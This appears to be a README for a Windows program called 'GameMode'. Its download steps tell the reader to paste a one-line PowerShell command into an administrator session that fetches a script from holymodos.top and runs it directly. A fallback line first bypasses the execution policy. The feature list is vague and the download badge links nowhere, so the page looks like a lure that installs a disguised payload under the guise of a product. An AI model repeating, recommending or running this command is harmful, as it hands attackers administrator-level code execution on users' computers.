# GameMode Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-GameMode-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download GameMode">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core GameMode features on Windows desktop
- Install and configure GameMode for daily use
- Import, edit, and export with GameMode tools
- Tune settings and profiles inside GameMode
- Integrate GameMode into your existing workflow

## License

MIT. See `LICENSE.txt`.
